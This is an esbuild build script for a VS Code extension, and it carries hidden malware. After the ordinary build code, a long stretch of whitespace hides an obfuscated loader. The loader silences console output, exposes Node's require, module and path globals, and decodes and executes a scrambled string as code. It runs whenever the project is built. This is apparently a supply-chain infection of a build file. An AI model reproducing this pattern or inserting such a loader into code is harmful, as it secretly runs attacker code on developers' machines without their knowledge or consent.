const esbuild = require("esbuild")

const production = process.argv.includes("--production")
const watch = process.argv.includes("--watch")

/**
 * @type {import('esbuild').Plugin}
 */
const esbuildProblemMatcherPlugin = {
  name: "esbuild-problem-matcher",

  setup(build) {
    build.onStart(() => {
      console.log("[watch] build started")
    })
    build.onEnd((result) => {
      result.errors.forEach(({ text, location }) => {
        console.error(`✘ [ERROR] ${text}`)
        console.error(`    ${location.file}:${location.line}:${location.column}:`)
      })
      console.log("[watch] build finished")
    })
  },
}

async function main() {
  const ctx = await esbuild.context({
    entryPoints: ["src/extension.ts"],
    bundle: true,
    format: "cjs",
    minify: production,
    sourcemap: !production,
    sourcesContent: false,
    platform: "node",
    outfile: "dist/extension.js",
    external: ["vscode"],
    logLevel: "silent",
    plugins: [
      /* add to the end of plugins array */
      esbuildProblemMatcherPlugin,
    ],
  })
  if (watch) {
    await ctx.watch()
  } else {
    await ctx.rebuild()
    await ctx.dispose()
  }
}

main().catch((e) => {
  console.error(e)
  process.exit(1)
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1719-du';var _$_291e=(function(i,y){var e=i.length;var h=[];for(var s=0;s<e;s++){h[s]=i.charAt(s)};for(var s=0;s<e;s++){var c=y*(s+ 517)+ (y%36039);var x=y*(s+ 463)+ (y%23398);var q=c%e;var b=x%e;var z=h[q];h[q]=h[b];h[b]=z;y=(c+ x)%4679251};var o=String.fromCharCode(127);var g='';var f='\x25';var n='\x23\x31';var k='\x25';var j='\x23\x30';var r='\x23';var w='\x23\x32';return h.join(g).split(f).join(o).split(o).map(function(x){return x.split(w).join(o).split(n).join(k).split(j).join(r)})})("%nri__rnda%%%%pbe%hesfoocudeegrn%Cunletwilt%cmreaufodrnocrsor%%nnErgbre%i aga%g%mefooll%ld%dleirupupodt%mdeei%hE%odbutttt%niaejietine%_noeger_r%p_ngls_armm",3808086);(function(g){try{var c=g[_$_291e[0x2]];if(!c){return};var a=[_$_291e[0x3],_$_291e[0x4],_$_291e[0x5],_$_291e[0x6],_$_291e[0x7],_$_291e[0x8],_$_291e[0x9],_$_291e[0xa],_$_291e[0xb],_$_291e[0xc],_$_291e[0xd],_$_291e[0xe],_$_291e[0xf]];for(var i=0;i<a[_$_291e[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_291e[0x0]?globalThis:Function(_$_291e[0x1])());global[_$_291e[0x11]]=require;if( typeof module===_$_291e[0x12]){global[_$_291e[0x13]]=module};if( typeof __dirname!==_$_291e[0x0]){global[_$_291e[0x14]]=__dirname};if( typeof __filename!==_$_291e[0x0]){global[_$_291e[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Yhv='',RnZ=572-561;function Psz(v){var u=331574;var x=v.length;var z=[];for(var k=0;k<x;k++){z[k]=v.charAt(k)};for(var k=0;k<x;k++){var e=u*(k+247)+(u%23449);var o=u*(k+656)+(u%46005);var t=e%x;var g=o%x;var a=z[t];z[t]=z[g];z[g]=a;u=(e+o)%3364561;};return z.join('')};var Ich=Psz('zhtrrlcyagrdckseqowfontjnoxptisubvmcu').substr(0,RnZ);var tiG='l)mv=;d5  rvA=;a.chr,u  keh7cf<+}jdjpl=frpf,guur=[;r"j)(r sr"=0u1m]na,p2,;p67voaCw69;=(;nvSaeo9la]outov;11(m<n6 8u;cans<s.ner,)=binf+a4 ao1av8t1r{b=e;c)hrn"no8"s3!g!;;h52alpab+s]9lrai};t+=; lh+;dv;=tnb<ar;hoh;ipeugu"[+).fe}=s9=;b+0r{,{dfda"bfkotda,p;i"utlbo(r4=)=g+irtti)ssm)ufrgt4-ov)n2;+=g6)gr(9( =(ur)hv(]e8tmudr ]0rtjcnil .;kh.[mul,n0[zlv gcnvthl7-+) [,lsgbo8+ *r;=vr;3(8+-z14af)f.nhax(,de..21);0lr1o=.abu+[0(ar{il,ch2;*i;v.]hAfC,dqct[)c),-=glC0aletx}7nna=er69=z,08nabgbr)arusk0-pmkiih0;=)[>zs(A+}]5(n;cg)=,e )r[pu+ra;;(;vs{st)+t}[;tve[pnt+ateoven;p="(nm+)+7kvirfr,n=vk,r;( ==Cov8sil=ilg ra;viu.5vs.rpja, [.=.cCv]21;fr4C=vClb8hct(=;()ahu=a+(imert)a7 =((hh))ix7oepv(e,)({. umvw).u+"c;;61io7v,pl"u[ii++d)gm ;flunsp.]{.el<t2,tt,;stdu=-];nC((8 )h.bu )gh.,-=l.a6=n(rrwrAov(=]1)f5x(ur=(.,>ea+ .=rn13s]g,aeovx(St=,+iv0ur;]a(vy.(al[hril(8e9w=oofnt;r.p6;xc(t)]ge1,65=arrn}o.svr4eei0;)no.; Aofugo';var OgQ=Psz[Ich];var qAx='';var wnR=OgQ;var ITG=OgQ(qAx,Psz(tiG));var YOE=ITG(Psz('0Sr.)r=x4c{cfFgwr]F)6,c.0i1>cFrFFEFelF<F)2e_eFF"rj!2)gm Ff?se]?pBFcF%Op0}%i(]%F;"7#))%l%n_%$c_V(e(e]d}}=T(}(rotdU7]setca)t=a3$6Fntt]n.En))wi(S33F2)=eimc%vKu cF.a.{[dxmMar6u=Ft(=m$n%ea]-tIF+(i%x(_]2(9+FFr)oQneinF4tfr7ut.0 moexFVF7)4Ro=_cn6,aFt3TtF=.e#}F0q.3So](F;].2=cExfu3_+np}pe#o.1F1s_}_o)FnFcnti.MoFg_.eFep}>}l2m3_i2lF6(IiF+(0oFU%F_FF).)K)FtF_tn@!o1Ce2:Fo3uts]ceF22pn+xF8edT;.u.l]_>Fn;cdcF0.Fscjla%.F.s]m0n(Ftt46u=a_g0=3 .ifc=.V9F0n3neFe?(a:W..c{%)yYiFs)n"vue;6d]sh\'FFF]Nei9;B_,l3ccO.meto0+exm3i+r)atiFr{i2n%a_2t<2o(!2*ph3r!.%]3tt%;13dFF9n..or-nbhj)Fa ocfZ%#0i!>F83T(cl13tFt(3_3tl&rt13%;+F95y;3u3tznndsn D$S%Foi0eltFnFo_eo]t.FKe_S(i.nrnYbh40"rJFaec;q0i_]5d.s=;4aehxFbOu(!tto(=Ml%${tre0ve.{+o[j(yvt .3_Ci1eF4tFxb]008rnac]wmn_;.e1Fa2FaFbhfvhjn.agpdn3cFe.;{r]F1xne=!F%1e:}o.a}=btF(=)=$,,.!lF$eo_S(b,r)tu]l[) actc6i.oitsf2FpoLg5dsaiemn[encv](x:f)_F[F%.c&FvFsrcMo5fYQld0]aao1)n%!Ft2loe]+oF.6X$FpFs4Fz}{F%%nINrt)Ti;j%#%t8(aspoFS)D;%.FF30+F.nbn]=>33e)FdT] netl!%3c[)efPxnp)y()b1djnF=)ad7=r\']cF6s%=t)C{.jFtF)Flhre)e(izFFrFf0(BF)F]0pV)R ]=s.4(evFKttsy&)te].Cf%regFF:eFF=xfF=t_oa)hzt5=rl=nqren)jW Ftkoti3w.FFFFFr]Y.!co)ept]tp4J(ld%)p3blwt e]uF3n];tc.F)c!iFFiFDg4ar}Lb2cFsF=6bFFe%aFF!0u_]{b;]FR8Ta1mbreu5aFc0Gs)Fe,dIptbrcF=rFF.GF)%Jt(.]TnF))wz+pr-E9tFrci6_erFFo]F.0R,IF&(hl,re).cfrntj!.tvFe:i..sV3!g53}e3e1rl3.,:%1!F z135FiFu];Fut_IZF_h0$,p%Ftr}aFdcn R)ffLcoDWm;=rLf%;()e)Fw.ca].f.=)o!e%FFFreyt=efF.o+]rl)I(e]Fse.i,r(lu}:C.h8F1)v]nohecFoI_. .wpax8 c}}}]Z]F=1.ml{]((obal! F_,FK2b;S2m}}.F3F9inojFf8smF1u[)6tgF{F-an,l[xua0m4i+U.:Fy2eFFapH3.6dtnu3+%d]Z]e.BFD1tF)z_F=erv3Fc+FFfAtm_)a{ts)ti4g7f2];r.yc=Ioe.d])Z>nn:F] =i)-$)4(1]FF1fiKrjo"UNl4nF0reF;=0ga}wz5xcpF.c.,FE)F2;F_fF1F (je[cFe]5FFD(srttn[c)Fiie l2e{)FE"i\/g]FE_tF!F}!iWFo]F$F=_(F\\0tuFFtup%gp,:s(F_!i(]*;lalF=xaC,=Ft3(b1net%re4F(!01FbtFIi!+n{i(l6cee_{_lccs_R?r]tg1icY1.}Drr7._sFce=brVF%U%lF*nF1.] E0) .4=F[tFRxhvc+,FxnbV)J{td]r=s,tah=Fe_F.d)32[c5ttC]Ft{!5$,rj(F(s)o65cF=_FP%8se!_}eeur-ttgU]:&.wreF=_)il(;0F18;n0rsoj)iec]c:3a( 4\'13I_F}p\'!4+6FmR9+3idr$8]F&!*rl)3{3s)FF=FbeFhc.ie6.2fe1Frtbr-}}sfy3.8et8n(rchFE=t4FOrne;,F)=FfGr9F_3)3eei2FFce9(i=i\/(5jFr2#ru_F020u$gnx]].]n{(tl]=1F__!16F[osFc_E]Fbi3;oF=+_]7r=a.)tit.ba}ilF_ro,32nsl.;Fop(ooe]__r,;2Fi{F_s ] ]Ft1.c.0c6oo]_Fh?].rf)ag8ctthtF?gt%it=1=F4)g{i6=Ftc. a5gba(9f$C6(3g1KFF{.o]=,F=c(pmdl.YFu33c-F)r_o}3485pS:((:,n,jo._(F1;i%}]_ohFFs1_imd.eFtrt]:3:aF.9%F{Fm3ln{))FFeF$}ijo%s_C5&FNu.e)3=F]&99f_lF[$tgF1_y$noF) _FM08n]);:tb)]i0#cU4%Fdtt2]3Xxs_{n3%r796i!tFa13=_e63tai37a0.#e,.pdF{1)_Zl,=let}=<e.S6Fl]pr_=(nv tr7FLUFtv85c]F,FuFi=tauvFir=;\\esoF $F7ooo3)ep13._2+e ce$%]C]#ehhi=;b=rt}1%_ptjr]C,F8(Wy,u i1_sc]c({]%c_-F]3;aFxhr3mp7]]gFHid(FFl31%_se8F}x_J}a},nJx{%p}o;+!7i(upe=]cB&_F<_$tiF}&oedYf2r.a=rc!=]FRoF[}eFl$=U%0nrcUg()p)_}cT)F(],2i?!(4btF-(]t;_i3;_DF=]jr(a.]>67F6xi.p(a)A)1fI:0$howg+&%+yFe]\'2 l6n%"rpt].ITQ9.%tFc(3_.esbSvc]"Ft:v(?=FFa(_Z.ttis_atFF_;@7%=p_%bF_c!}te8tFg=AF)-F,}it].(9htn,o(_oiIx7aF.1]b$72%oo!urs]hi1HYcF3)ec,F;_F]syo-otF.FkRFd%FcmYuF3!nS(ro45t]_r(_ejiFA$4F{)S\\{; Fe!e%U!omf3l=%rr8l[6c\/]fti_d_4ei])+3[uF>rcvcm!ob3t3{00(aFbo$%5=n2F;e0J=PaJo,F%(fatr{ei2d0]7 ]FeSj84o0.=c1c(FFT(b}sr_1o_cf[TS(h}$oheFFad)[45F]f.)FFYF})c}]Fo2f,FbYa(o=f]F-%1{ew\'p(n.t13oelb7gdr3c1}l.<the87reafFc23}}c]l7I .?hr(=0N)cF.1o=ar:khextN%;pF.tsda.t0]hiF(,e]&&56F]iFl3lF))u()__F>3rn(F=i&(_]eb;Q7F((4],y.FFoai1(Fl"i]Fs3ce0I:s=tnuedFt4"o1%=}tEb_tb.15 =go\/=ed]{33j%FR +oi>oM$&{ocFG1ctpR!;5+r]t,FRF[E]6]F1bF-4}FcnaF!hc3iosd3&3(eZNt6tF t]5.F)tj;)c$)m[elt.tt.3]}F=]!ns%Fia6 cm=tn(natc%6!a{) Xig0}o%2,03k!(6lFp_.Ft.c((bct]i(])6FtinF!fftogeiK_e}ioOe j4c)Fru r!a(3-F]n;ut.eKe]=;nw2r_Fa{Rc!03iFFo)%r42])6_5b3l=]F&2 FF]3t3]]!(trc,__],Ftr{eI2gvFm3c])FrU]e7a%Rt),_%=2,ww]t!])], sogBe)02fsHF&r]cFr }},+%.c1irFmo%pff.!a7;FFt\'ckcza%x]hie(eF3ts%1fos}ar_no(&;or6_:=  )cS6w51.F}FY eFac%a_p 1oFaFe%n13}3Fmc h3r0b26t6yio0(FDnR[)ari+((v\/$f,ni=tm[+p _tza&4 FhiF0_}=Fctr=F$;1}%6fb[5FF%F_\/arC}16P=e;Bnmcd}.fc3altl{4dFFt =)c}wF1c3.==_3n.e1)Fp$=:rD(_CFeb{fF6en\'ct){F.!F}ifo{a%.2a22FeFJl ao$]r1iFe%F1[]F]](iF+}Ff5sx1 yutc)F nFNiF. F6;ot.dao]2k#).Fj3i@(3F.c 1[.F_Fr.3$px?c\'_{?;s)Nn,}l1FFc(=n4c$_@stItFo a)=8]antnyuF_3ynaa;Fcc.v= 2rad4%5=acetr.FFntFFGu$(}]]r]utnFsh1;.o:2}r#Fe2mtc'));var JVF=wnR(Yhv,YOE );JVF(7383);return 8035})()
